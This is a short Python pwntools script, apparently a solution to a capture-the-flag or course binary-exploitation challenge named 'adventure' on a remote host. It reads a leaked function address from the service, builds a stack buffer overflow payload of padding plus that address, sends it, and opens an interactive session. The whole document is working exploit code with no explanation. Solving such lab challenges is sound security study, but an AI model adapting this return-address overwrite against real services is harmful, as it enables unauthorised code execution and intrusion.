from pwn import *

host = '6447.lol'
port = '6002'
local = './binaries/adventure/adventure'

p = remote(host, port)
# p = process(local)
p.recvuntil(b'@')
ext = p.recvuntil(b'\n', drop=True).strip()
win_addr = int(ext, 16)
print(hex(win_addr))
default_str = 'Hey its me Rin!!'
print(len(default_str))
payload = b'A' * ((0x30) - len(default_str) + 8) + p64(win_addr)
p.sendline(payload);
p.interactive()